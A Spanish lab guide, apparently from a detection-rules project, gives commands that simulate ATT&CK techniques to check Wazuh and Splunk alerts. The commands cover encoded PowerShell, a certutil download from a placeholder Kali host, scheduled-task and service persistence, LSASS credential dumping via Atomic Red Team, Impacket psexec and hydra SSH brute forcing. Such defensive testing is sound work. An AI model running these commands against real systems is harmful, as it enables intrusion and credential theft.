# Cómo probar cada regla en el laboratorio

> ⚠️ Ejecuta estas pruebas **solo en máquinas de tu laboratorio**, nunca en equipos ajenos o de producción.
> Requisitos en la víctima Windows: Sysmon instalado (con eventos 1 y 10 activos) y el agente de Wazuh o el Universal Forwarder de Splunk.

Para cada prueba: ejecuta el comando → busca la alerta en Wazuh / Splunk → anota el resultado en la tabla del final.

---

## 1. PowerShell con comando codificado — T1059.001

```powershell
# Codifica un comando inofensivo y ejecútalo
$cmd = 'Write-Host "Detection-Rules test"'
$b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
powershell.exe -NoProfile -enc $b64
```

**Esperado:** Sysmon EID 1 → regla Wazuh `100101` / búsqueda `proc_creation_win_powershell_encoded_command.spl`.

## 2. Descarga con certutil — T1105

En tu Kali: `python3 -m http.server 8000` (con un `test.txt` en la carpeta).

```cmd
certutil.exe -urlcache -split -f http://<IP_KALI>:8000/test.txt C:\Users\Public\test.txt
```

**Esperado:** regla `100102`. Windows Defender también puede saltar: es normal.

## 3. Tarea programada sospechosa — T1053.005

```cmd
schtasks /create /tn "DR-Test" /tr "powershell.exe -NoProfile -c calc.exe" /sc onlogon /f
:: Limpieza
schtasks /delete /tn "DR-Test" /f
```

**Esperado:** regla `100103`.

## 4. Acceso a LSASS — T1003.001

Con Atomic Red Team (en una VM de laboratorio, con Defender desactivado si hace falta):

```powershell
Invoke-AtomicTest T1003.001 -ShowDetailsBrief   # ver los tests disponibles
Invoke-AtomicTest T1003.001 -TestNumbers <n>     # elegir uno (p. ej. procdump o comsvcs.dll)
```

**Esperado:** Sysmon EID 10 con `TargetImage` = lsass.exe → regla `100104`.

## 5. Servicio sospechoso — T1543.003

```cmd
sc.exe create DRTest binPath= "cmd.exe /c echo test > C:\Users\Public\dr.txt" start= demand
:: Limpieza
sc.exe delete DRTest
```

O desde Kali con Impacket contra la VM: `impacket-psexec <usuario>@<IP_WINDOWS>`.

**Esperado:** evento 7045 en el log System → regla `100105`.

## 6. Fuerza bruta SSH — T1110.001

Desde Kali contra tu máquina Linux / T-Pot:

```bash
hydra -l root -P /usr/share/wordlists/fasttrack.txt -t 4 ssh://<IP_VICTIMA>
```

**Esperado:** regla `100110` (y la búsqueda `lnx_sshd_bruteforce.spl`).

---

## Resultados

| # | Regla | Wazuh | Splunk | Falsos positivos observados | Fecha |
|---|-------|:-----:|:------:|-----------------------------|-------|
| 1 | PowerShell codificado | ⬜ | ⬜ | | |
| 2 | certutil download | ⬜ | ⬜ | | |
| 3 | schtasks sospechoso | ⬜ | ⬜ | | |
| 4 | Acceso a LSASS | ⬜ | ⬜ | | |
| 5 | Servicio sospechoso | ⬜ | ⬜ | | |
| 6 | Fuerza bruta SSH | ⬜ | ⬜ | | |

Cambia ⬜ por ✅ cuando la alerta salte, y añade una captura en `docs/img/`.
